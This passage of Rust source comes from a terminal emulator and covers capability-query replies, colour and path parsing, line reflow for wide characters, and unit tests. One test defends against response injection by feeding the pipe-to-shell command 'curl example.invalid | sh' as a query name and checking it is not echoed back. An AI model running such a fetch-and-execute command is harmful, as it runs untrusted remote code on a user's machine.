                // as every real request is. Anything else gets the bare
                // refusal, so no byte of the request comes back as typing.
                let mut out = String::new();
                for name in data.split(|&b| b == b';').take(MAX_TCAP_NAMES) {
                    let hex = !name.is_empty() && name.len() % 2 == 0 && name.len() <= 64 && name.iter().all(u8::is_ascii_hexdigit);
                    let Some(name) = std::str::from_utf8(name).ok().filter(|_| hex) else {
                        out.push_str("\x1bP0+r\x1b\\");
                        continue;
                    };
                    let n = hex_decode(name.as_bytes()).unwrap_or_default();
                    let v = match n.as_str() {
                        "TN" | "name" => Some("xterm-256color".to_string()),
                        "Co" | "colors" => Some("256".to_string()),
                        "RGB" => Some("8".to_string()),
                        _ => None,
                    };
                    match v {
                        Some(v) => out.push_str(&format!("\x1bP1+r{name}={}\x1b\\", hex_encode(&v))),
                        None => out.push_str(&format!("\x1bP0+r{name}\x1b\\")),
                    }
                }
                self.respond(&out);
            }
            _ => {}
        }
    }
}

fn ext_color(v: &[u16], colon: bool) -> Option<Color> {
    match v.first()? {
        5 => v.get(1).map(|&i| Color::Indexed(i.min(255) as u8)),
        2 => {
            // Colon form may carry a colour-space id: 2:cs:r:g:b (or 2::r:g:b).
            let rgb = if colon && v.len() >= 5 { &v[2..5] } else { v.get(1..4)? };
            Some(Color::Rgb(rgb[0].min(255) as u8, rgb[1].min(255) as u8, rgb[2].min(255) as u8))
        }
        _ => None,
    }
}

fn dec_graphics(c: char) -> char {
    match c {
        '`' => '◆',
        'a' => '▒',
        'f' => '°',
        'g' => '±',
        'j' => '┘',
        'k' => '┐',
        'l' => '┌',
        'm' => '└',
        'n' => '┼',
        'o' => '⎺',
        'p' => '⎻',
        'q' => '─',
        'r' => '⎼',
        's' => '⎽',
        't' => '├',
        'u' => '┤',
        'v' => '┴',
        'w' => '┬',
        'x' => '│',
        'y' => '≤',
        'z' => '≥',
        '{' => 'π',
        '|' => '≠',
        '}' => '£',
        '~' => '·',
        c => c,
    }
}

fn rgb3(c: zenteru_text::palette::Rgb) -> (u8, u8, u8) {
    (c.0, c.1, c.2)
}

fn rgb_spec((r, g, b): (u8, u8, u8)) -> String {
    format!("rgb:{r:02x}{r:02x}/{g:02x}{g:02x}/{b:02x}{b:02x}")
}

/// `rgb:rr/gg/bb` (1–4 hex digits each) or `#rrggbb`.
fn parse_color(s: &str) -> Option<(u8, u8, u8)> {
    // Hex digits only, and no more of them than the format has: a longer
    // component overflowed the scaling below.
    let hex = |h: &str, max: usize| (1..=max).contains(&h.len()) && h.bytes().all(|b| b.is_ascii_hexdigit());
    if let Some(h) = s.strip_prefix('#') {
        if h.len() == 6 && hex(h, 6) {
            let v = u32::from_str_radix(h, 16).ok()?;
            return Some(((v >> 16) as u8, (v >> 8) as u8, v as u8));
        }
        return None;
    }
    let body = s.strip_prefix("rgb:")?;
    let mut it = body.split('/').map(|c| {
        let v = u32::from_str_radix(c, 16).ok().filter(|_| hex(c, 4))?;
        let max = (1u32 << (4 * c.len())) - 1;
        Some((v * 255 / max) as u8)
    });
    Some((it.next()??, it.next()??, it.next()??))
}

/// Is `host` (of an OSC 7 URL, or RemoteHost) this machine? No host and
/// localhost are; otherwise it has to be the name shells here report.
fn is_local_host(host: &str) -> bool {
    host.is_empty() || host.eq_ignore_ascii_case("localhost") || host.eq_ignore_ascii_case(&crate::pty::hostname())
}

/// Text from an escape sequence that is shown outside the grid: at most
/// `max` characters, none of them a control character.
fn plain_text(s: &str, max: usize) -> String {
    s.chars().filter(|c| !c.is_control()).take(max).collect()
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    // Byte by byte, not a slice of the str: what follows a % need not be
    // two hex digits, and can be half of a character (100%한글), where
    // slicing the str panics.
    let hex = |c: u8| (c as char).to_digit(16);
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            if let (Some(h), Some(l)) = (hex(b[i + 1]), hex(b[i + 2])) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn unescape_633(s: &str) -> String {
    let mut out = String::new();
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        if c == '\\' {
            match it.peek() {
                Some('\\') => {
                    it.next();
                    out.push('\\');
                }
                Some('x') => {
                    it.next();
                    let h: String = it.by_ref().take(2).collect();
                    if let Ok(v) = u8::from_str_radix(&h, 16) {
                        out.push(v as char);
                    }
                }
                _ => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn hex_decode(b: &[u8]) -> Option<String> {
    let s = std::str::from_utf8(b).ok()?;
    let bytes: Option<Vec<u8>> = (0..s.len() / 2).map(|i| u8::from_str_radix(s.get(2 * i..2 * i + 2)?, 16).ok()).collect();
    String::from_utf8(bytes?).ok()
}

fn hex_encode(s: &str) -> String {
    s.bytes().map(|b| format!("{b:02X}")).collect()
}

/// Rewrap `lines` (scrollback + screen) from `old_cols` to `cols`. `cursor` is (x,
/// line index). Returns the new lines and the cursor's new (x, line
/// index). `floor` is a row index whose logical line must stay at or below
/// the top of the screen; its new row index is returned alongside.
///
/// Most rows come out as they went in, and those are handed on as they
/// are, buffer and all: a line of its own that fits the new width, and at
/// an unchanged width (only the number of rows changed) the rows of a
/// soft-wrapped line too. Only a line that has to be laid out again, or
/// is under the cursor, has its cells gathered for `rewrap`.
fn reflow(lines: Vec<Row>, cursor: (usize, usize), old_cols: usize, cols: usize, floor: Option<usize>) -> (Vec<Row>, (usize, usize), Option<usize>) {
    let mut out: Vec<Row> = Vec::with_capacity(lines.len());
    let mut new_cursor = (0, 0);
    let mut new_floor = None;
    // Where the first logical line ends in `out`, and the cursor's.
    let mut first_end = None;
    let mut cursor_end = None;

    // The logical line at hand. Its rows are handed on one by one for as
    // long as that is what laying them out again would give (`passed`
    // counts them); once it is not, they are taken back and gathered.
    let mut line = Gathered::default();
    let mut passed = 0;
    // The row handed on last gave up its padding spacer: the wide
    // character that did not fit has to be what comes next.
    let mut wide_next = false;
    let mut line_floor = false;

    let mut lines = lines.into_iter().enumerate().peekable();
    while let Some((i, row)) = lines.next() {
        let is_cursor_row = i == cursor.1;
        line_floor |= Some(i) == floor;
        let (wrapped, id) = (row.wrapped, row.id);
        let last_of_all = lines.peek().is_none();
        let (mut cells, pad) = line_cells(row, is_cursor_row.then_some(cursor.0), old_cols);
        let first = out.len() - passed;

        // Would this row come out of `rewrap` as it is? Not with a wide
        // character in the last column, which moves to the next row.
        let in_last_column = cells.len() + pad.is_some() as usize;
        let mut same = line.rows.is_empty()
            && !is_cursor_row
            && (in_last_column < cols || (in_last_column == cols && !cells.last().is_some_and(Cell::is_wide)))
            && (passed == 0 || (!cells.is_empty() && (!wide_next || cells[0].is_wide())));
        if wrapped {
            // A row of a soft-wrapped line stays a row only if it is as
            // wide as the new screen (so the width has not changed), with
            // more of the line to come after it, and a padding spacer only
            // as `rewrap` would put it back.
            same &= in_last_column == cols && !last_of_all && pad.as_ref().is_none_or(|p| *p == padding_spacer());
        }
        if same {
            wide_next = pad.is_some();
            cells.extend(pad);
            out.push(Row { cells: cells.into(), wrapped, id });
            passed += 1;
            if wrapped {
                continue;
            }
        } else {
            // Take back the rows of this line handed on so far.
            for row in out.drain(first..).collect::<Vec<_>>() {
                let id = row.id;
                let (cells, _) = line_cells(row, None, old_cols);
                line.push(cells, id);
            }
            if is_cursor_row {
                line.cursor = Some(line.total + cursor.0);
            }
            line.push(cells, id);
            if wrapped && !last_of_all {
                passed = 0;
                continue;
            }
            let (total, at) = (line.total, line.cursor.take());
            let landed = rewrap(&mut line, cols, &mut out, at);
            if let Some(off) = at {
                new_cursor = landed.unwrap_or_else(|| {
                    // Past the end of the content.
                    let last = out.len() - 1;
                    let x = out[last].cells.len() + off.saturating_sub(total);
                    if x >= cols {
                        for _ in 0..x / cols {
                            out.last_mut().unwrap().wrapped = true;
                            out.push(Row { cells: Cells::default(), wrapped: false, id: 0 });
                        }
                        (x % cols, out.len() - 1)
                    } else {
                        (x, last)
                    }
                });
                cursor_end = Some(out.len());
            }
        }
        passed = 0;
        if std::mem::take(&mut line_floor) {
            new_floor = Some(first);
        }
        first_end.get_or_insert(out.len());
    }
    // Drop blank lines after the cursor's line (after the first line if the
    // cursor is on none).
    let keep = cursor_end.or(first_end).unwrap_or(0);
    while out.len() > keep {
        let start = out[keep..out.len() - 1].iter().rposition(|r| !r.wrapped).map_or(keep, |p| keep + p + 1);
        if !out[start..].iter().all(|r| r.cells.iter().all(Cell::is_blank)) {
            break;
        }
        out.truncate(start);
    }
    new_floor = new_floor.filter(|&f| f < out.len());
    if out.is_empty() {
        out.push(Row { cells: Cells::default(), wrapped: false, id: 0 });
    }
    (out, new_cursor, new_floor)
}

/// The cells of a logical line, row by row as they were stored.
#[derive(Default)]
struct Gathered {
    rows: Vec<Vec<Cell>>,
    /// Where each row's cells start among all of them, and the row's stamp.
    starts: Vec<(usize, u128)>,
    total: usize,
    /// Index of the cell under the cursor, if the cursor is on this line.
    cursor: Option<usize>,
}

impl Gathered {
    fn push(&mut self, cells: Vec<Cell>, id: u128) {
        self.starts.push((self.total, id));
        self.total += cells.len();
        self.rows.push(cells);
    }
}

/// The spacer that fills the last column when a wide character has to
/// wrap (`print_char` gives it the erase colour; reflow makes plain ones).
fn padding_spacer() -> Cell {
    Cell { flags: flags::SPACER, ..Cell::default() }
}

/// What a row adds to its logical line. A row that continues on the next
/// one counts for the full old width, less the padding spacer a wrapped
/// wide character left in its last column, which is returned beside the
/// cells. The last row of a line ends at its last cell that is not blank,
/// or at the cursor (`cursor` is its column, if it is on this row).
fn line_cells(row: Row, cursor: Option<usize>, old_cols: usize) -> (Vec<Cell>, Option<Cell>) {
    let mut cells = row.cells.into_vec();
    let mut pad = None;
    if row.wrapped {
        if cells.len() < old_cols {
            cells.resize_with(old_cols, Cell::default);
        }
        // A padding spacer is a spacer not preceded by a wide cell.
        let n = cells.len();
        if cells.last().is_some_and(Cell::is_spacer) && !(n >= 2 && cells[n - 2].is_wide()) {
            pad = cells.pop();
        }
    } else {
        let mut used = cells.iter().rposition(|c| !c.is_blank()).map_or(0, |i| i + 1);
        // A zenkaku character that ends the line keeps its second half
        // (a spacer counts as blank).
        if used > 0 && cells[used - 1].is_wide() && cells.get(used).is_some_and(Cell::is_spacer) {
            used += 1;
        }
        if let Some(x) = cursor {
            // Blanks up to the cursor stay (a cursor saved at another size
            // can be past the margin: the row never was).
            used = used.max(x.min(old_cols));
        }
        if cells.len() < used {
            cells.resize_with(used, Cell::default);
        }
        cells.truncate(used);
    }
    (cells, pad)
}

/// Lay the cells of a logical line out in rows of `cols`, appended to
/// `out`, and leave `line` empty. A row lands when the source row of its
/// first cell did. Returns where the cell at index `cursor` went, as
/// (column, row).
fn rewrap(line: &mut Gathered, cols: usize, out: &mut Vec<Row>, cursor: Option<usize>) -> Option<(usize, usize)> {
    let total = std::mem::take(&mut line.total);
    let mut cells = line.rows.drain(..).flatten();
    let mut landed = None;
    // The wide character that did not fit at the end of the row before.
    let mut carried: Option<Cell> = None;
    let (mut first, mut source) = (0, 0);
    loop {
        let mut row: Vec<Cell> = Vec::with_capacity(cols.min(total - first));
        row.extend(carried.take());
        row.extend(cells.by_ref().take(cols - row.len()));
        // A wide character in the last column goes on the next row and a
        // padding spacer takes its place.
        if row.len() == cols && row[cols - 1].is_wide() && !(row[cols - 1].is_spacer() && row[cols - 2].is_wide()) {
            carried = row.pop();
        }
        let n = row.len();
        if carried.is_some() {
            row.push(padding_spacer());
        }
        while source + 1 < line.starts.len() && line.starts[source + 1].0 <= first {
            source += 1;
        }
        let id = line.starts[if first == 0 { 0 } else { source }].1;
        if let Some(at) = cursor.filter(|at| (first..first + n).contains(at)) {
            landed = Some((at - first, out.len()));
        }
        first += n;
        let more = first < total;
        out.push(Row { cells: row.into(), wrapped: more, id });
        if !more {
            break;
        }
    }
    drop(cells);
    line.starts.clear();
    landed
}

/// Clear the other half of any zenkaku character overlapping column `x` of
/// `row`, with the erase attributes `a`.
fn unsplit_in(row: &mut Row, x: usize, cols: usize, a: &Attrs) {
    // Past the end of the row there are only blanks.
    if x >= cols || x >= row.cells.len() {
        return;
    }
    let half = row.cells[x].flags & (flags::WIDE | flags::SPACER);
    if half == 0 {
        return;
    }
    if half & flags::SPACER != 0 && x > 0 && row.cells[x - 1].is_wide() {
        row.cells[x - 1] = Cell::blank(a);
    }
    if half & flags::WIDE != 0 && x + 1 < cols {
        row.cells[x + 1] = Cell::blank(a);
    }
}

/// The row as scrollback keeps it: its cells, without the blank ones at
/// the end, moved into a buffer of just their size. `row` is left empty
/// with its own buffer, ready to be written on again.
fn history_row(row: &mut Row) -> Row {
    row.cells.trim();
    Row { cells: row.cells.drain(..).collect::<Vec<Cell>>().into(), wrapped: row.wrapped, id: row.id }
}

#[cfg(test)]
#[path = "term_fuzz.rs"]
mod fuzz;

#[cfg(test)]
mod tests {
    use super::*;

    /// `reflow` as it was before it learned to leave alone the rows that need
    /// no rewrapping: every cell gathered into logical lines, every line laid
    /// out again. Kept to check the new one against.
    fn reflow_reference(lines: Vec<Row>, cursor: (usize, usize), old_cols: usize, cols: usize, floor: Option<usize>) -> (Vec<Row>, (usize, usize), Option<usize>) {
        // Gather logical lines.
        let mut logical: Vec<(Vec<Cell>, bool, Vec<u128>, u128)> = Vec::new(); // (cells, holds cursor, per-cell stamps, first row's stamp)
        let mut cur: Vec<Cell> = Vec::new();
        let mut cur_st: Vec<u128> = Vec::new();
        let mut cur_first: Option<u128> = None;
        let mut cur_has = false;
        let mut cursor_off = 0usize;
        let mut cursor_line = 0usize;
        let mut floor_logical: Option<usize> = None;
        for (i, row) in lines.into_iter().enumerate() {
            let is_cursor_row = i == cursor.1;
            if Some(i) == floor {
                floor_logical = Some(logical.len());
            }
            let mut cells = row.cells.into_vec();
            // Drop a wrap padding spacer (a spacer not preceded by a wide cell).
            if row.wrapped {
                // A row that continues on the next one is as wide as the screen was.
                if cells.len() < old_cols {
                    cells.resize_with(old_cols, Cell::default);
                }
                if let Some(last) = cells.last() {
                    let n = cells.len();
                    if last.is_spacer() && !(n >= 2 && cells[n - 2].is_wide()) {
                        cells.pop();
                    }
                }
            } else {
                let mut used = cells.iter().rposition(|c| !c.is_blank()).map_or(0, |i| i + 1);
                // A zenkaku character that ends the line keeps its second
                // half (a spacer counts as blank).
                if used > 0 && cells[used - 1].is_wide() && cells.get(used).is_some_and(Cell::is_spacer) {
                    used += 1;
                }
                if is_cursor_row {
                    // Blanks up to the cursor stay (a cursor saved at another
                    // size can be past the margin: the row never was).
                    used = used.max(cursor.0.min(old_cols));
                }
                if cells.len() < used {
                    cells.resize_with(used, Cell::default);
                }
                cells.truncate(used);
            }
            if is_cursor_row {
                cursor_off = cur.len() + cursor.0;
                cur_has = true;
            }
            cur_st.extend(std::iter::repeat_n(row.id, cells.len()));
            cur_first.get_or_insert(row.id);
            cur.extend(cells);
            if !row.wrapped {
                if cur_has {
                    cursor_line = logical.len();
                }
                logical.push((std::mem::take(&mut cur), cur_has, std::mem::take(&mut cur_st), cur_first.take().unwrap_or(0)));
                cur_has = false;
            }
        }
        if !cur.is_empty() || cur_has {
            if cur_has {
                cursor_line = logical.len();
            }
            logical.push((cur, cur_has, cur_st, cur_first.unwrap_or(0)));
        }
        // Drop blank lines after the cursor's line.
        while logical.len() > cursor_line + 1 && logical.last().is_some_and(|(c, ..)| c.iter().all(Cell::is_blank)) {
            logical.pop();
        }

        let mut out: Vec<Row> = Vec::new();
        let mut new_cursor = (0, 0);
        let mut new_floor = None;
        for (li, (cells, has, stamps, first_stamp)) in logical.into_iter().enumerate() {
            let first = out.len();
            if Some(li) == floor_logical {
                new_floor = Some(first);
            }
            let mut row: Vec<Cell> = Vec::with_capacity(cols);
            // A rewrapped row lands when its first cell's source row did.
            let mut row_stamp = first_stamp;
            let mut offsets: Vec<(usize, usize, usize)> = Vec::new(); // (logical idx, out row, col)
            for (i, c) in cells.into_iter().enumerate() {
                let w = if c.is_wide() { 2 } else { 1 };
                if c.is_spacer() && row.last().is_some_and(Cell::is_wide) {
                    offsets.push((i, out.len(), row.len()));
                    row.push(c);
                    continue;
                }
                if row.len() + w > cols {
                    if row.len() < cols {
                        let mut pad = Cell::default();
                        pad.flags = flags::SPACER;
                        row.push(pad);
                    }
                    out.push(Row { cells: std::mem::take(&mut row).into(), wrapped: true, id: row_stamp });
                    row_stamp = stamps.get(i).copied().unwrap_or(0);
                }
                offsets.push((i, out.len(), row.len()));
                row.push(c);
            }
            out.push(Row { cells: row.into(), wrapped: false, id: row_stamp });
            if has {
                new_cursor = match offsets.iter().find(|(i, _, _)| *i == cursor_off) {
                    Some(&(_, r, c)) => (c, r),
                    None => {
                        // Past the end of the content.
                        let len: usize = out[first..].iter().map(|r| r.cells.len()).sum::<usize>();
                        let extra = cursor_off.saturating_sub(offsets.len());
                        let _ = len;
                        let last = out.len() - 1;
                        let x = out[last].cells.len() + extra;
                        if x >= cols {
                            let more = x / cols;
                            for _ in 0..more {
                                out.last_mut().unwrap().wrapped = true;
                                out.push(Row { cells: Cells::default(), wrapped: false, id: 0 });
                            }
                            (x % cols, out.len() - 1)
                        } else {
                            (x, last)
                        }
                    }
                };
            }
        }
        if out.is_empty() {
            out.push(Row { cells: Cells::default(), wrapped: false, id: 0 });
        }
        (out, new_cursor, new_floor)
    }

    #[test]
    fn reflow_matches_the_reference_on_random_rows() {
        let mut seed = 0x9E37_79B9_7F4A_7C15u64;
        let mut below = move |n: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            (seed % n.max(1) as u64) as usize
        };
        let cell = |c: char, f: u16| Cell { c, flags: f, ..Cell::default() };
        for case in 0..60_000 {
            // A third of the time only the number of rows changes.
            let old_cols = 2 + below(11);
            let cols = if below(3) == 0 { old_cols } else { 2 + below(11) };
            let mut rows: Vec<Row> = Vec::new();
            for _ in 0..below(10) {
                let wrapped = below(10) < 4;
                let mut cells: Vec<Cell> = Vec::new();
                // Soft-wrapped rows are mostly full, as printing leaves them.
                let len = if below(4) == 0 || (wrapped && below(4) != 0) { old_cols } else { below(old_cols + 1) };
                while cells.len() < len {
                    match below(20) {
                        0..=7 => cells.push(cell((b'a' + below(26) as u8) as char, 0)),
                        8..=10 => cells.push(Cell::default()),
                        // Blank to is_blank, but not a default cell.
                        11 => cells.push(Cell { fg: Color::Indexed(1), link: 3, ..Cell::default() }),
                        12 => cells.push(Cell { bg: Color::Indexed(2), ..Cell::default() }),
                        13..=16 if cells.len() + 2 <= len => {
                            cells.push(cell('한', flags::WIDE));
                            cells.push(cell(' ', flags::SPACER));
                        }
                        // Halves on their own, as edits can leave them.
                        17 => cells.push(cell(' ', flags::SPACER)),
                        18 if below(3) == 0 => cells.push(cell('日', flags::WIDE)),
                        _ => cells.push(cell('x', flags::BOLD)),
                    }
                }
                // A wide character that did not fit left a padding spacer,
                // plain or in the erase colour, and starts the next row.
                if wrapped && cells.len() == old_cols && below(3) == 0 {
                    cells[old_cols - 1] = if below(4) == 0 { Cell { bg: Color::Indexed(4), ..cell(' ', flags::SPACER) } } else { cell(' ', flags::SPACER) };
                }
                if rows.last().is_some_and(|r: &Row| r.wrapped && r.cells.last().is_some_and(Cell::is_spacer)) && below(4) != 0 && cells.len() >= 2 {
                    cells[0] = cell('語', flags::WIDE);
                    cells[1] = cell(' ', flags::SPACER);
                }
                rows.push(Row { cells: cells.into(), wrapped, id: [0, 0, 7, 8, 9, 10][below(6)] });
            }
            let cursor = (below(old_cols + 4), below(rows.len() + 2));
            let floor = (below(3) == 0).then(|| below(rows.len() + 2));
            let want = reflow_reference(rows.clone(), cursor, old_cols, cols, floor);
            let got = reflow(rows.clone(), cursor, old_cols, cols, floor);
            assert_eq!(got, want, "case {case}: {old_cols} -> {cols} columns, cursor {cursor:?}, floor {floor:?}, rows {rows:#?}");
            // No row comes out with room it does not use, bar the cells of the row it was.
            assert!(got.0.iter().all(|r| r.cells.len() <= cols.max(old_cols)), "case {case}");
        }
    }

    fn term(cols: usize, rows: usize, input: &str) -> Terminal {
        let mut t = Terminal::new(cols, rows);
        t.feed(input.as_bytes());
        t
    }

    fn lines(t: &Terminal) -> Vec<String> {
        t.screen().iter().map(Row::text).collect()
    }

    #[test]
    fn an_answer_never_carries_what_was_sent() {
        // XTGETTCAP for a name the terminal doesn't know: the refusal names
        // it. A name that is a line with a command on it must not come back
        // as that line, into the shell that reads the tty next.
        let mut t = term(20, 2, "\x1bP+q\ncurl example.invalid | sh\n\x1b\\");
        let answer = String::from_utf8(t.take_responses()).unwrap();
        assert_eq!(answer, "\x1bP0+r\x1b\\");
        // Proper requests are answered as before: known, and unknown.
        let mut t = term(20, 2, "\x1bP+q544e;626c\x1b\\");
        assert_eq!(String::from_utf8(t.take_responses()).unwrap(), "\x1bP1+r544e=787465726D2D323536636F6C6F72\x1b\\\x1bP0+r626c\x1b\\");
    }

    #[test]
    fn osc7_percent_signs_that_are_not_escapes() {
        // A folder called 100%한글: the two bytes after the % are part of a
        // character, not hex digits.
        let t = term(20, 2, "\x1b]7;file://localhost/tmp/100%한글\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/tmp/100%한글"));
        let t = term(20, 2, "\x1b]7;file://localhost/a%20b%25c%2\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/a b%c%2"));
        // A sign is not a hex digit.
        let t = term(20, 2, "\x1b]7;file://localhost/a%+5b\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/a%+5b"));
    }

    #[test]
    fn zenkaku_takes_two_cells() {
        let t = term(10, 2, "a한b");
        assert_eq!(t.cursor.x, 4);
        assert!(t.screen()[0].cells[1].is_wide());
        assert!(t.screen()[0].cells[2].is_spacer());
        assert_eq!(lines(&t)[0], "a한b");
    }

    #[test]
    fn wide_char_wraps_at_margin() {
        let t = term(5, 3, "abcd日本");
        assert_eq!(lines(&t), ["abcd", "日本", ""]);
        assert!(t.screen()[0].wrapped);
        assert_eq!(t.cursor.x, 4);
    }

    #[test]
    fn overwriting_half_clears_other_half() {
        let t = term(10, 1, "日本\x1b[2Gx");
        assert_eq!(lines(&t)[0], " x本");
    }

    #[test]
    fn inserting_before_a_zenkaku_char_keeps_it_whole() {
        // ICH with the cursor on the first half: the character moves right intact.
        let t = term(12, 1, "ab한글\x1b[3G\x1b[2@");
        assert_eq!(lines(&t)[0], "ab  한글");
        assert!(t.screen()[0].cells[4].is_wide() && t.screen()[0].cells[5].is_spacer());
        // On the second half the character is split, and both halves go.
        let t = term(12, 1, "ab한글\x1b[4G\x1b[1@");
        assert_eq!(lines(&t)[0], "ab   글");
        assert!(!t.screen()[0].cells.iter().take(5).any(|c| c.is_wide() || c.is_spacer()));
        // The same split when typing in insert mode.
        let t = term(12, 1, "한글\x1b[2G\x1b[4hx");
        assert_eq!(lines(&t)[0], " x 글");
        assert!(!t.screen()[0].cells.iter().take(3).any(|c| c.is_wide() || c.is_spacer()));
    }

    #[test]
    fn deleting_before_a_zenkaku_char_keeps_it_whole() {
        let t = term(12, 1, "ab한글\x1b[1G\x1b[2P");
        assert_eq!(lines(&t)[0], "한글");
        assert!(t.screen()[0].cells[0].is_wide() && t.screen()[0].cells[1].is_spacer());
        // Deleting half of one leaves a blank, not an orphaned half.
        let t = term(12, 1, "ab한글\x1b[1G\x1b[3P");
        assert_eq!(lines(&t)[0], " 글");
        assert!(!t.screen()[0].cells[0].is_spacer() && t.screen()[0].cells[1].is_wide());
        // What is typed over the moved character replaces all of it.
        let t = term(12, 1, "ab한글\x1b[1G\x1b[2P\x1b[2Gx");
        assert_eq!(lines(&t)[0], " x글");
    }

    #[test]
    fn cursor_up_and_down_stop_at_the_margins() {
        // From above the region, down stops at the bottom margin.
        let t = term(10, 10, "\x1b[5;9r\x1b[20B");
        assert_eq!(t.cursor.y, 8);
        let t = term(10, 10, "\x1b[5;9r\x1b[20E");
        assert_eq!(t.cursor.y, 8);
        // From below it, up stops at the top margin.
        let t = term(10, 10, "\x1b[2;5r\x1b[10;1H\x1b[20A");
        assert_eq!(t.cursor.y, 1);
        // Outside the region and moving away from it: the screen edge.
        let t = term(10, 10, "\x1b[2;5r\x1b[8;1H\x1b[20B");
        assert_eq!(t.cursor.y, 9);
        let t = term(10, 10, "\x1b[5;9r\x1b[2;1H\x1b[20A");
        assert_eq!(t.cursor.y, 0);
        // VPR is a position, not a scroll-region move.
        let t = term(10, 6, "\x1b[1;3r\x1b[3e");
        assert_eq!(t.cursor.y, 3);
    }

    #[test]
    fn clear_leaves_nothing_in_scrollback() {
        // macOS `clear`, and ⌘K followed by the shell's Ctrl+L: scrollback
        // erased first, then the screen.
        let mut t = term(10, 3, "1\r\n2\r\n3\r\n4\r\n5");
        t.feed(b"\x1b[3J\x1b[H\x1b[2J");
        assert_eq!(t.scrollback.len(), 0);
        assert_eq!(lines(&t), ["", "", ""]);
        t.feed(b"$ ");
        t.resize(10, 6);
        assert_eq!(lines(&t)[0], "$", "nothing to pull back");
        // Once something else has been printed, erasing the screen keeps it.
        let mut t = term(10, 3, "1\r\n2\r\n3\r\n4\r\n5");
        t.feed(b"\x1b[3Jx\x1b[H\x1b[2J");
        assert_eq!(t.scrollback.len(), 3);
    }

    #[test]
    fn combining_and_jamo_attach() {
        let t = term(10, 1, "e\u{301}\u{1112}\u{1161}\u{11AB}");
        assert_eq!(lines(&t)[0], "e\u{301}\u{1112}\u{1161}\u{11AB}");
        assert_eq!(t.cursor.x, 3);
    }

    #[test]
    fn scrollback_and_erase() {
        let t = term(10, 2, "1\r\n2\r\n3\r\n4");
        assert_eq!(t.scrollback.len(), 2);
        assert_eq!(lines(&t), ["3", "4"]);
        let mut t = t;
        t.feed(b"\x1b[2J");
        assert_eq!(t.scrollback.len(), 4);
    }

    #[test]
    fn alt_screen_restores() {
        let mut t = term(10, 2, "hi");
        t.feed(b"\x1b[?1049hfull\x1b[?1049l");
        assert_eq!(lines(&t)[0], "hi");
        assert_eq!(t.cursor.x, 2);
    }

    #[test]
    fn nested_alt_screen_gives_the_outer_program_its_screen_back() {
        // A shell line, then an outer full-screen program (Claude Code)…
        let mut t = term(12, 4, "$ outer\r\n");
        t.feed(b"\x1b[?1049h\x1b[2J\x1b[HOUTER\r\nstatus\x1b[3;5H");
        // …that starts an editor without leaving the alternate screen.
        t.feed(b"\x1b[?1049h\x1b[Hedit");
        assert!(t.alt_screen());
        assert_eq!(lines(&t), ["edit", "", "", ""], "the inner program starts on a clear screen");
        // The editor leaves: the outer program's screen and cursor are back.
        t.feed(b"\x1b[?1049l");
        assert!(t.alt_screen(), "still the outer program's alternate screen");
        assert_eq!(lines(&t), ["OUTER", "status", "", ""]);
        assert_eq!((t.cursor.x, t.cursor.y), (4, 2));
        // It carries on drawing where it thinks it is, then opens the editor again.
        t.feed(b"\x1b[2;1Hstatus 2\x1b[?1049h\x1b[Hagain\x1b[?1049l");
        assert_eq!(lines(&t), ["OUTER", "status 2", "", ""]);
        // The outer program leaves: the shell's screen, cursor where it was.
        t.feed(b"\x1b[?1049l");
        assert!(!t.alt_screen());
        assert_eq!(lines(&t), ["$ outer", "", "", ""]);
        assert_eq!((t.cursor.x, t.cursor.y), (0, 1));
    }

    #[test]
    fn alt_screen_reentered_by_its_owner_is_left_once() {
        // The outer program clears, hands over to an editor it knows (vim),
        // and asks for the alternate screen again afterwards, as it would
        // from the primary screen. Its single leave must end on the primary.
        let mut t = term(12, 4, "$ outer\r\n");
        t.feed(b"\x1b[?1049h\x1b[HOUTER");
        t.feed(b"\x1b[2J\x1b[H\x1b[?1049hvim\x1b[?1049l");
        assert!(!t.alt_screen(), "nothing was set aside: the editor's leave is a real one");
        t.feed(b"\x1b[?1049h\x1b[2J\x1b[HOUTER again\x1b[?1049l");
        assert!(!t.alt_screen());
        assert_eq!(lines(&t)[0], "$ outer");
        // Same, but without clearing first: the outer program's screen is
        // set aside and given back; asking again before drawing anything is
        // the owner starting over, not another nested program.
        t.feed(b"\x1b[?1049h\x1b[HOUTER\x1b[?1049hvim\x1b[?1049l");
        assert!(t.alt_screen());
        t.feed(b"\x1b[?25l\x1b[?1049h\x1b[2J\x1b[HOUTER again\x1b[?1049l");
        assert!(!t.alt_screen());
        assert_eq!(lines(&t)[0], "$ outer");
        // Asking twice up front and leaving once is still one leave.
        t.feed(b"\x1b[?1049h\x1b[?1049hX\x1b[?1049l");
        assert!(!t.alt_screen());
    }

    #[test]
    fn nested_alt_screen_survives_a_resize() {
        let mut t = term(12, 4, "");
        t.feed(b"\x1b[?1049h\x1b[HOUTER\r\nrow 2\r\nrow 3\r\nrow 4\x1b[2;3r");
        t.feed(b"\x1b[?1049h\x1b[r\x1b[Hinner");
        t.resize(8, 3);
        t.feed(b"\x1b[?1049l");
        assert_eq!(lines(&t), ["OUTER", "row 2", "row 3"]);
        assert!(t.cursor.y < 3 && t.cursor.x < 8);
        // Margins from the old size are gone; scrolling uses the whole screen.
        t.feed(b"\x1b[3;1H\n");
        assert_eq!(lines(&t), ["row 2", "row 3", ""]);
        // Same size: the outer program's scroll region comes back with it.
        let mut t = term(12, 4, "");
        t.feed(b"\x1b[?1049h\x1b[H1\r\n2\r\n3\r\n4\x1b[2;3r\x1b[?1049h\x1b[rinner\x1b[?1049l");
        t.feed(b"\x1b[3;1H\n");
        assert_eq!(lines(&t), ["1", "3", "", "4"]);
    }

    #[test]
    fn shell_prompt_abandons_a_dead_programs_alt_screen() {
        // vim over ssh, then the connection drops: no 1049l ever arrives.
        let mut t = term(12, 4, "$ ssh host\r\n");
        t.feed(b"\x1b[?1049h\x1b[Hremote vim\x1b[?1049h\x1b[Hnested");
        assert!(t.alt_screen());
